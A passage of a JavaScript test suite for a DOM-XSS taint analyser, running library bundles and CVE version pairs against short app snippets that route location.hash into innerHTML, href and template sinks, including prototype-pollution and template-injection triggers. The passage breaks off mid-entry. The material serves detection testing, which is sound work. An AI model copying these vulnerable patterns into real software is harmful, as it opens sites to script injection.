      const safeUrlFn = vm.runInNewContext('(' + urlHelper.code.replace(/%NAME%/g, '__safeUrl') + ')');
      for (const u of dangerous) {
        if (safeUrlFn(u) !== undefined) return 'expected __safeUrl(' + u + ') === undefined';
      }
      if (safeUrlFn('https://example.com/a') !== 'https://example.com/a') {
        return 'expected __safeUrl to preserve https URL';
      }
      const navHelper = domConvert.RUNTIME_HELPERS && domConvert.RUNTIME_HELPERS.nav;
      if (!navHelper || typeof navHelper.code !== 'string') {
        return 'missing RUNTIME_HELPERS.nav.code';
      }
      const safeNavFn = vm.runInNewContext(
        '(' + navHelper.code.replace(/%NAME%/g, '__safeNav').replace(/%EXTRA%/g, '') + ')',
        { URL, location: { href: 'https://example.com/' } }
      );
      for (const u of dangerous) {
        if (safeNavFn(u) !== undefined) return 'expected __safeNav(' + u + ') === undefined';
      }
      if (safeNavFn('https://example.com/a') !== 'https://example.com/a') {
        return 'expected __safeNav to preserve https URL';
      }
      const out = await domConvert.convertJsFile(`
        var o = {};
        unknownFn(o, location.hash);
        document.getElementById('out').innerHTML = o.html;
      `);
      if (!out || (!out.includes('__jsaHtml') && !out.includes('textContent'))) {
        return 'expected domConvert.convertJsFile to rewrite dynamic innerHTML safely';
      }
      return null;
    },
  },
  {
    id: 'consumer-taint-report-summary',
    async run() {
      const rep = await taintReport.analyze(`
        document.getElementById('out').innerHTML = location.hash.slice(1);
      `);
      if (!rep || !Array.isArray(rep.flows) || rep.flows.length !== 1) {
        return 'expected taintReport.analyze to emit 1 flow';
      }
      return null;
    },
  },
];

// ---------------------------------------------------------------------------
// 4. Optional cached real-world corpus scale checks (--corpus)
// ---------------------------------------------------------------------------

function buildCorpusHtml(bodyHtml, libFiles, appJs) {
  const scripts = (Array.isArray(libFiles) ? libFiles : [libFiles])
    .map(f => '<script src="' + f + '"></script>')
    .join('');
  return '<!doctype html><html><body>' + bodyHtml +
    scripts +
    '<script>' + appJs + '</script>' +
    '</body></html>';
}

const CORPUS_CASES = [
  {
    id: 'corpus-lodash-4.17.21-escape-tn',
    bundle: 'lodash.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'document.getElementById("out").innerHTML = _.escape(location.hash.slice(1));',
    expectedMaxFlows: 0,
    allowPartial: false,
    budget: { timeoutMs: 25000 },
    verify: (trace) => {
      const appCall = trace.calls.some(c => c.site && c.site.file === 'index.html' && c.callee && c.callee.methodName === 'escape');
      if (!appCall) return 'app script on index.html did not invoke _.escape (vacuous)';
      const ih = trace.innerHtmlAssignments.find(a => a.location && a.location.file === 'index.html');
      if (!ih) return 'app innerHTML assignment on index.html not reached (vacuous)';
      const hasUrlTaint = ih.value && ih.value.labels && ih.value.labels.has('url');
      if (!hasUrlTaint) return 'innerHTML value lost url taint label before sanitization check (vacuous)';
      return null;
    },
  },
  {
    id: 'corpus-lodash-4.17.21-trim-tp',
    bundle: 'lodash.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'document.getElementById("out").innerHTML = _.trim(location.hash.slice(1));',
    expectedMinFlows: 1,
    allowPartial: false,
    budget: { timeoutMs: 25000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f => f.sink && f.sink.prop === 'innerHTML' && f.sink.location && f.sink.location.file === 'index.html');
      return hit ? null : 'expected innerHTML taint flow on index.html';
    },
  },
  {
    id: 'corpus-jquery-3.7.1-text-tn',
    bundle: 'jquery.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: '$("#out").text(location.hash.slice(1));',
    expectedMaxFlows: 0,
    allowPartial: false,
    budget: { timeoutMs: 25000 },
    verify: (trace) => {
      const appTextCall = trace.calls.some(c => c.site && c.site.file === 'index.html' && c.callee && c.callee.methodName === 'text');
      if (!appTextCall) return 'app script on index.html did not invoke .text() (vacuous)';
      const mut = trace.domMutations.some(m =>
        m.kind === 'textContent' && m.target && m.target.domCell === 'dom:getElementById(out)' &&
        m.site && m.site.file === 'jquery.min.js'
      );
      return mut ? null : 'jQuery .text() did not reach textContent DOM mutation on #out (vacuous)';
    },
  },
  {
    id: 'corpus-jquery-3.7.1-attr-href-tp',
    bundle: 'jquery.min.js',
    bodyHtml: '<a id="link"></a>',
    appJs: '$("#link").attr("href", location.hash.slice(1));',
    expectedMinFlows: 1,
    allowPartial: false,
    budget: { timeoutMs: 25000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'url' && f.sink.prop === 'setAttribute(href)' &&
        f.sink.location && f.sink.location.file === 'jquery.min.js'
      );
      return hit ? null : 'expected setAttribute(href) url flow inside jquery.min.js';
    },
  },
  {
    id: 'corpus-jquery-3.7.1-html-tp',
    bundle: 'jquery.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: '$("#out").html(location.hash.slice(1));',
    expectedMinFlows: 1,
    allowPartial: false,
    budget: { timeoutMs: 45000 },
    verify: (trace) => {
      const hitHtml = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'html' && f.sink.prop === 'innerHTML' &&
        f.sink.location && f.sink.location.file === 'jquery.min.js'
      );
      if (!hitHtml) return 'expected innerHTML html flow inside jquery.min.js';
      const hitScript = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'code' && f.sink.prop === 'text' &&
        f.sink.location && f.sink.location.file === 'jquery.min.js'
      );
      return hitScript ? null : 'expected DOMEval script.text code flow inside jquery.min.js';
    },
  },
  {
    id: 'corpus-d3-7-text-tn',
    bundle: 'd3.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'd3.select("#out").text(location.hash.slice(1));',
    expectedMaxFlows: 0,
    allowPartial: false,
    budget: { timeoutMs: 30000 },
    verify: (trace) => {
      const appTextCall = trace.calls.some(c => c.site && c.site.file === 'index.html' && c.callee && c.callee.methodName === 'text');
      if (!appTextCall) return 'app script on index.html did not invoke .text() (vacuous)';
      const mut = trace.domMutations.some(m =>
        m.kind === 'textContent' && m.target && m.target.domCell === 'dom:getElementById(out)' &&
        m.site && m.site.file === 'd3.min.js'
      );
      return mut ? null : 'd3 .text() did not reach textContent DOM mutation on #out (vacuous)';
    },
  },
  {
    id: 'corpus-d3-7-attr-href-tp',
    bundle: 'd3.min.js',
    bodyHtml: '<a id="link"></a>',
    appJs: 'd3.select("#link").attr("href", location.hash.slice(1));',
    expectedMinFlows: 1,
    allowPartial: false,
    budget: { timeoutMs: 30000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'url' && f.sink.prop === 'setAttribute(href)' &&
        f.sink.location && f.sink.location.file === 'd3.min.js'
      );
      return hit ? null : 'expected setAttribute(href) url flow inside d3.min.js';
    },
  },
  {
    id: 'corpus-d3-7-html-tp',
    bundle: 'd3.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'd3.select("#out").html(location.hash.slice(1));',
    expectedMinFlows: 1,
    allowPartial: false,
    budget: { timeoutMs: 30000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'html' && f.sink.prop === 'innerHTML' &&
        f.sink.location && f.sink.location.file === 'd3.min.js'
      );
      return hit ? null : 'expected innerHTML html flow inside d3.min.js';
    },
  },
  {
    id: 'corpus-moment-2-format-parsed-tn',
    bundle: 'moment.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'document.getElementById("out").innerHTML = moment(location.hash.slice(1), "YYYY-MM-DD").format("YYYY-MM-DD");',
    expectedMaxFlows: 0,
    allowPartial: false,
    budget: { timeoutMs: 25000 },
    verify: (trace) => {
      const hasFormat = trace.calls.some(c => c.site && c.site.file === 'index.html' && c.callee && c.callee.methodName === 'format');
      if (!hasFormat) return 'app script on index.html did not invoke .format() (vacuous)';
      const hasSink = trace.innerHtmlAssignments.some(a => a.location && a.location.file === 'index.html');
      return hasSink ? null : 'innerHTML sink on index.html was not reached (vacuous)';
    },
  },
  {
    id: 'corpus-moment-2-user-format-tp',
    bundle: 'moment.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'document.getElementById("out").innerHTML = moment("2026-01-01").format(location.hash.slice(1));',
    expectedMinFlows: 1,
    allowPartial: false,
    budget: { timeoutMs: 25000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'html' && f.sink.prop === 'innerHTML' &&
        f.sink.location && f.sink.location.file === 'index.html'
      );
      return hit ? null : 'expected innerHTML html flow on index.html from user-controlled moment format string';
    },
  },
  {
    id: 'corpus-vue-3-text-tn',
    bundle: 'vue.prod.min.js',
    bodyHtml: '<div id="app"></div>',
    appJs: 'Vue.render(Vue.h("div", location.hash.slice(1)), document.getElementById("app"));',
    expectedMaxFlows: 0,
    allowPartial: false,
    budget: { timeoutMs: 30000 },
    verify: (trace) => {
      const appRender = trace.calls.some(c => c.site && c.site.file === 'index.html' && c.callee && c.callee.methodName === 'render');
      if (!appRender) return 'app script on index.html did not invoke Vue.render() (vacuous)';
      const textMut = trace.domMutations.some(m =>
        m.kind === 'textContent' && m.site && m.site.file === 'vue.prod.min.js'
      );
      if (!textMut) return 'Vue.render() did not reach textContent DOM mutation inside vue.prod.min.js (vacuous)';
      const mountMut = trace.domMutations.some(m =>
        m.kind === 'insertBefore' && m.target && m.target.domCell === 'dom:getElementById(app)' &&
        m.site && m.site.file === 'vue.prod.min.js'
      );
      return mountMut ? null : 'Vue.render() did not mount node onto #app via insertBefore (vacuous)';
    },
  },
  {
    id: 'corpus-vue-3-href-tp',
    bundle: 'vue.prod.min.js',
    bodyHtml: '<div id="app"></div>',
    appJs: 'Vue.render(Vue.h("a", { href: location.hash.slice(1) }, "go"), document.getElementById("app"));',
    expectedMinFlows: 1,
    allowPartial: false,
    budget: { timeoutMs: 30000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'url' && f.sink.prop === 'href' &&
        f.sink.location && f.sink.location.file === 'vue.prod.min.js'
      );
      return hit ? null : 'expected href url flow inside vue.prod.min.js';
    },
  },
  {
    id: 'corpus-vue-3-innerHTML-tp',
    bundle: 'vue.prod.min.js',
    bodyHtml: '<div id="app"></div>',
    appJs: 'Vue.render(Vue.h("div", { innerHTML: location.hash.slice(1) }), document.getElementById("app"));',
    expectedMinFlows: 1,
    allowPartial: false,
    budget: { timeoutMs: 30000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'html' && f.sink.prop === 'innerHTML' &&
        f.sink.location && f.sink.location.file === 'vue.prod.min.js'
      );
      return hit ? null : 'expected innerHTML html flow inside vue.prod.min.js';
    },
  },
  {
    id: 'corpus-vue-3-createApp-text-tn',
    bundle: 'vue.prod.min.js',
    bodyHtml: '<div id="app"></div>',
    appJs: 'Vue.createApp({ render() { return Vue.h("div", location.hash.slice(1)); } }).mount("#app");',
    expectedMaxFlows: 0,
    allowPartial: false,
    budget: { timeoutMs: 30000 },
    verify: (trace) => {
      const appMount = trace.calls.some(c => c.site && c.site.file === 'index.html' && c.callee && c.callee.methodName === 'mount');
      if (!appMount) return 'app script on index.html did not invoke app.mount() (vacuous)';
      const textMut = trace.domMutations.some(m =>
        m.kind === 'textContent' && m.site && m.site.file === 'vue.prod.min.js'
      );
      return textMut ? null : 'Vue.createApp().mount() did not reach textContent DOM mutation inside vue.prod.min.js (vacuous)';
    },
  },
  {
    id: 'corpus-vue-3-createApp-href-tp',
    bundle: 'vue.prod.min.js',
    bodyHtml: '<div id="app"></div>',
    appJs: 'Vue.createApp({ render() { return Vue.h("a", { href: location.hash.slice(1) }, "Go"); } }).mount("#app");',
    expectedMinFlows: 1,
    allowPartial: false,
    budget: { timeoutMs: 30000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'url' &&
        (f.sink.prop === 'setAttribute(href)' || f.sink.prop === 'href') &&
        f.sink.location && f.sink.location.file === 'vue.prod.min.js'
      );
      return hit ? null : 'expected href url flow inside vue.prod.min.js';
    },
  },
  {
    id: 'corpus-vue-3-createApp-innerHTML-tp',
    bundle: 'vue.prod.min.js',
    bodyHtml: '<div id="app"></div>',
    appJs: 'Vue.createApp({ render() { return Vue.h("div", { innerHTML: location.hash.slice(1) }); } }).mount("#app");',
    expectedMinFlows: 1,
    allowPartial: false,
    budget: { timeoutMs: 30000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'html' && f.sink.prop === 'innerHTML' &&
        f.sink.location && f.sink.location.file === 'vue.prod.min.js'
      );
      return hit ? null : 'expected innerHTML html flow inside vue.prod.min.js';
    },
  },
  // Three.js r128 (603 KB minified ES6 classes + inheritance)
  {
    id: 'corpus-three-r128-fileloader-html-tp',
    bundle: 'three.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'var fl = new THREE.FileLoader(); fl.setResponseType("document"); fl.load("data:text/html," + location.hash.slice(1));',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 25000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'html' && f.sink.prop === 'parseFromString.arg0' &&
        f.sink.location && f.sink.location.file === 'three.min.js'
      );
      return hit ? null : 'expected DOMParser.parseFromString html flow inside three.min.js';
    },
  },
  {
    id: 'corpus-three-r128-fileloader-text-tn',
    bundle: 'three.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'var fl = new THREE.FileLoader(); fl.setResponseType("text"); fl.load("data:text/plain," + location.hash.slice(1));',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 25000 },
    verify: (trace) => {
      const hasLoad = trace.calls.some(c => c.site && c.site.file === 'index.html' && c.callee && c.callee.methodName === 'load');
      return hasLoad ? null : 'app script on index.html did not invoke FileLoader.load() (vacuous)';
    },
  },
  {
    id: 'corpus-three-r128-object3d-name-tp',
    bundle: 'three.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'var o = new THREE.Object3D(); o.name = location.hash.slice(1); document.getElementById("out").innerHTML = o.name;',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 25000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'html' && f.sink.prop === 'innerHTML' &&
        f.sink.location && f.sink.location.file === 'index.html'
      );
      return hit ? null : 'expected innerHTML html flow through THREE.Object3D#name on index.html';
    },
  },
  {
    id: 'corpus-three-r128-color-hex-tn',
    bundle: 'three.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'document.getElementById("out").innerHTML = new THREE.Color(location.hash.slice(1)).getHexString();',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 25000 },
    verify: (trace) => {
      const hasHex = trace.calls.some(c => c.site && c.site.file === 'index.html' && c.callee && c.callee.methodName === 'getHexString');
      if (!hasHex) return 'app script on index.html did not invoke Color.getHexString() (vacuous)';
      const hasSink = trace.innerHtmlAssignments.some(a => a.location && a.location.file === 'index.html');
      return hasSink ? null : 'innerHTML assignment on index.html was not reached (vacuous)';
    },
  },
  // React 18.2.0 + ReactDOM 18.2.0 (real production UMD peer bundles, zero stubs)
  {
    id: 'corpus-reactdom-18-text-tn',
    bundles: ['react.min.js', 'react-dom.min.js'],
    bodyHtml: '<div id="root"></div>',
    appJs: 'ReactDOM.render(React.createElement("div", null, location.hash.slice(1)), document.getElementById("root"));',
    expectedMaxFlows: 0,
    allowPartial: true,
    options: { z3: false },
    budget: { timeoutMs: 25000 },
    verify: (trace) => {
      const appRender = trace.calls.some(c => c.site && c.site.file === 'index.html' && c.callee && c.callee.methodName === 'render');
      if (!appRender) return 'app script on index.html did not invoke ReactDOM.render() (vacuous)';
      const textMut = trace.domMutations.some(m => m.kind === 'textContent' && m.site && m.site.file === 'react-dom.min.js');
      return textMut ? null : 'ReactDOM.render() did not reach textContent DOM mutation inside react-dom.min.js (vacuous)';
    },
  },
  {
    id: 'corpus-reactdom-18-dangerous-html-tp',
    bundles: ['react.min.js', 'react-dom.min.js'],
    bodyHtml: '<div id="root"></div>',
    appJs: 'ReactDOM.render(React.createElement("div", { dangerouslySetInnerHTML: { __html: location.hash.slice(1) } }), document.getElementById("root"));',
    expectedMinFlows: 1,
    allowPartial: true,
    options: { z3: false },
    budget: { timeoutMs: 25000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'html' && f.sink.prop === 'innerHTML' &&
        f.sink.location && f.sink.location.file === 'react-dom.min.js'
      );
      return hit ? null : 'expected innerHTML html flow inside react-dom.min.js';
    },
  },
  {
    id: 'corpus-reactdom-18-href-tp',
    bundles: ['react.min.js', 'react-dom.min.js'],
    bodyHtml: '<div id="root"></div>',
    appJs: 'ReactDOM.render(React.createElement("a", { href: location.hash.slice(1) }, "go"), document.getElementById("root"));',
    expectedMinFlows: 1,
    allowPartial: true,
    options: { z3: false },
    budget: { timeoutMs: 25000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'url' && f.sink.prop === 'setAttribute(href)' &&
        f.sink.location && f.sink.location.file === 'react-dom.min.js'
      );
      return hit ? null : 'expected setAttribute(href) url flow inside react-dom.min.js';
    },
  },
  // AngularJS 1.8.3 (177 KB minified jqLite)
  {
    id: 'corpus-angular-1.8-text-tn',
    bundle: 'angular.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'angular.element(document.getElementById("out")).text(location.hash.slice(1));',
    expectedMaxFlows: 0,
    allowPartial: true,
    options: { z3: false },
    budget: { timeoutMs: 12000 },
    verify: (trace) => {
      const appText = trace.calls.some(c => c.site && c.site.file === 'index.html' && c.callee && c.callee.methodName === 'text');
      if (!appText) return 'app script on index.html did not invoke jqLite .text() (vacuous)';
      const textMut = trace.domMutations.some(m =>
        m.kind === 'textContent' && m.site && m.site.file === 'angular.min.js'
      );
      return textMut ? null : 'jqLite .text() did not reach textContent DOM mutation inside angular.min.js (vacuous)';
    },
  },
  {
    id: 'corpus-angular-1.8-html-tp',
    bundle: 'angular.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'angular.element(document.getElementById("out")).html(location.hash.slice(1));',
    expectedMinFlows: 1,
    allowPartial: true,
    options: { z3: false },
    budget: { timeoutMs: 12000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'html' && f.sink.prop === 'innerHTML' &&
        f.sink.location && f.sink.location.file === 'angular.min.js'
      );
      return hit ? null : 'expected innerHTML html flow inside angular.min.js';
    },
  },
  {
    id: 'corpus-angular-1.8-attr-href-tp',
    bundle: 'angular.min.js',
    bodyHtml: '<a id="link"></a>',
    appJs: 'angular.element(document.getElementById("link")).attr("href", location.hash.slice(1));',
    expectedMinFlows: 1,
    allowPartial: true,
    options: { z3: false },
    budget: { timeoutMs: 12000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'url' && f.sink.prop === 'setAttribute(href)' &&
        f.sink.location && f.sink.location.file === 'angular.min.js'
      );
      return hit ? null : 'expected setAttribute(href) url flow inside angular.min.js';
    },
  },
  // --- Real Minified CVE A/B Pairs (jsanalyze/.corpus/cve-ab/) ---
  // 1. Lodash 4.17.11 vs 4.17.15 — CVE-2019-10744 (_.defaultsDeep prototype pollution)
  {
    id: 'cve-lodash-4.17.11-defaultsDeep-vuln',
    bundle: 'cve-ab/lodash-4.17.11.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'var p = JSON.parse(location.hash.slice(1)); _.defaultsDeep({}, p); var o = {}; if (o.polluted) document.getElementById("out").innerHTML = o.polluted;',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 45000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.prop === 'innerHTML' && f.sink.location && f.sink.location.file === 'index.html'
      );
      return hit ? null : 'expected innerHTML flow via _.defaultsDeep prototype pollution on index.html';
    },
  },
  {
    id: 'cve-lodash-4.17.15-defaultsDeep-patch',
    bundle: 'cve-ab/lodash-4.17.15.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'var p = JSON.parse(location.hash.slice(1)); _.defaultsDeep({}, p); var o = {}; if (o.polluted) document.getElementById("out").innerHTML = o.polluted;',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 30000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'index.html' && c.callee && c.callee.methodName === 'defaultsDeep');
      return hit ? null : 'app script did not invoke _.defaultsDeep (vacuous)';
    },
  },
  // 1b. Lodash 4.17.15 vs 4.17.21 — CVE-2020-8203 (_.zipObjectDeep prototype pollution)
  {
    id: 'cve-lodash-4.17.15-zipObjectDeep-vuln',
    bundle: 'cve-ab/lodash-4.17.15.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'var p = location.hash.slice(1); _.zipObjectDeep([p], [location.search.slice(1)]); var o = {}; if (o.polluted) document.getElementById("out").innerHTML = o.polluted;',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 30000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.prop === 'innerHTML' && f.sink.location && f.sink.location.file === 'index.html'
      );
      return hit ? null : 'expected innerHTML flow via _.zipObjectDeep prototype pollution on index.html';
    },
  },
  {
    id: 'cve-lodash-4.17.21-zipObjectDeep-patch',
    bundle: 'cve-ab/lodash-4.17.21.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'var p = location.hash.slice(1); _.zipObjectDeep([p], [location.search.slice(1)]); var o = {}; if (o.polluted) document.getElementById("out").innerHTML = o.polluted;',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 30000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'index.html' && c.callee && c.callee.methodName === 'zipObjectDeep');
      return hit ? null : 'app script did not invoke _.zipObjectDeep (vacuous)';
    },
  },
  // 1c. Lodash 4.17.15 vs 4.17.21 — CVE-2021-23337 (_.template variable code injection)
  // Note: 4.17.21 guards `variable` with a denylist regex (`/[()=,{}\[\]\/\s]/`) rather
  // than a strict identifier allowlist and still interpolates it into `Function(...)`,
  // so flagging 4.17.21 is a sound warning (not a false positive).
  {
    id: 'cve-lodash-4.17.15-template-vuln',
    bundle: 'cve-ab/lodash-4.17.15.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: '_.template("hello", { variable: location.hash.slice(1) });',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 30000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'code' && f.sink.location && f.sink.location.file === 'lodash-4.17.15.min.js'
      );
      return hit ? null : 'expected code sink flow inside lodash-4.17.15.min.js';
    },
  },
  {
    id: 'cve-lodash-4.17.21-template-sound-warning',
    classification: 'sound-warning',
    bundle: 'cve-ab/lodash-4.17.21.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: '_.template("hello", { variable: location.hash.slice(1) });',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 30000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'code' && f.sink.location && f.sink.location.file === 'lodash-4.17.21.min.js'
      );
      return hit ? null : 'expected sound-warning code sink flow inside lodash-4.17.21.min.js';
    },
  },
  // 2. Underscore 1.12.0 vs 1.12.1 — CVE-2021-23358 (_.template variable code injection)
  {
    id: 'cve-underscore-1.12.0-template-vuln',
    bundle: 'cve-ab/underscore-1.12.0.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: '_.template("hello", { variable: location.hash.slice(1) });',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'code' && f.sink.location && f.sink.location.file === 'underscore-1.12.0.min.js'
      );
      return hit ? null : 'expected code sink flow inside underscore-1.12.0.min.js';
    },
  },
  {
    id: 'cve-underscore-1.12.1-template-patch',
    bundle: 'cve-ab/underscore-1.12.1.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: '_.template("hello", { variable: location.hash.slice(1) });',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'index.html' && c.callee && c.callee.methodName === 'template');
      return hit ? null : 'app script did not invoke _.template (vacuous)';
    },
  },
  // 3. jQuery 3.3.1 vs 3.4.1 — CVE-2019-11358 ($.extend(true, ...) prototype pollution)
  {
    id: 'cve-jquery-3.3.1-extend-vuln',
    bundle: 'cve-ab/jquery-3.3.1.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'var p = JSON.parse(location.hash.slice(1)); $.extend(true, {}, p); var o = {}; if (o.polluted) document.getElementById("out").innerHTML = o.polluted;',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 35000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.prop === 'innerHTML' && f.sink.location && f.sink.location.file === 'index.html'
      );
      return hit ? null : 'expected innerHTML flow via $.extend prototype pollution on index.html';
    },
  },
  {
    id: 'cve-jquery-3.4.1-extend-patch',
    bundle: 'cve-ab/jquery-3.4.1.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'var p = JSON.parse(location.hash.slice(1)); $.extend(true, {}, p); var o = {}; if (o.polluted) document.getElementById("out").innerHTML = o.polluted;',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 25000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'index.html' && c.callee && c.callee.methodName === 'extend');
      return hit ? null : 'app script did not invoke $.extend (vacuous)';
    },
  },
  // 3b. jQuery 3.4.1 vs 3.5.0 — CVE-2020-11022 ($.htmlPrefilter self-closing rawtext breakout)
  {
    id: 'cve-jquery-3.4.1-htmlPrefilter-vuln',
    bundle: 'cve-ab/jquery-3.4.1.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'var safe = location.hash.replace(/\\//g, ""); var markup = "<textarea><textarea />" + safe + "</textarea>"; document.getElementById("out").innerHTML = $.htmlPrefilter(markup);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 25000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.prop === 'innerHTML' && f.sink.location && f.sink.location.file === 'index.html'
      );
      return hit ? null : 'expected innerHTML flow via $.htmlPrefilter <textarea /> expansion (CVE-2020-11022)';
    },
  },
  {
    id: 'cve-jquery-3.5.0-htmlPrefilter-patch',
    bundle: 'cve-ab/jquery-3.5.0.min.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'var safe = location.hash.replace(/\\//g, ""); var markup = "<textarea><textarea />" + safe + "</textarea>"; document.getElementById("out").innerHTML = $.htmlPrefilter(markup);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 25000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'index.html' && c.callee && c.callee.methodName === 'htmlPrefilter');
      return hit ? null : 'app script did not invoke $.htmlPrefilter (vacuous)';
    },
  },
  // 4. qs 6.10.1 vs 6.10.3 — CVE-2022-24999 + safe/tainted query parsing
  {
    id: 'cve-qs-6.10.1-proto-override-vuln',
    bundle: 'cve-ab/qs-6.10.1.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'var r = Qs.parse("a[__proto__][x]=" + location.hash.slice(1), { allowPrototypes: true }); if (r.a && r.a.x) document.getElementById("out").innerHTML = r.a.x;',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 25000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.prop === 'innerHTML' && f.sink.location && f.sink.location.file === 'index.html'
      );
      return hit ? null : 'expected innerHTML flow via Qs.parse on index.html';
    },
  },
  {
    id: 'cve-qs-6.10.3-safe-tn',
    bundle: 'cve-ab/qs-6.10.3.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'var r = Qs.parse("msg=safe"); document.getElementById("out").innerHTML = r.msg;',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.innerHtmlAssignments.some(a => a.location && a.location.file === 'index.html');
      return hit ? null : 'innerHTML sink on index.html not reached (vacuous)';
    },
  },
  {
    id: 'cve-qs-6.10.3-tainted-tp',
    bundle: 'cve-ab/qs-6.10.3.js',
    bodyHtml: '<div id="out"></div>',
    appJs: 'var r = Qs.parse(location.search.slice(1)); document.getElementById("out").innerHTML = r.msg;',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 25000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.prop === 'innerHTML' && f.sink.location && f.sink.location.file === 'index.html'
      );
      return hit ? null : 'expected innerHTML flow from Qs.parse(location.search)';
    },
  },
  // 5. Immer 9.0.5 vs 9.0.6 — CVE-2021-3757 (applyPatches array-wrapped __proto__ bypass)
  {
    id: 'cve-immer-9.0.5-applyPatches-vuln',
    bundle: 'cve-ab/immer-9.0.5.min.js',
    bodyHtml: '<div id="out"></div>',
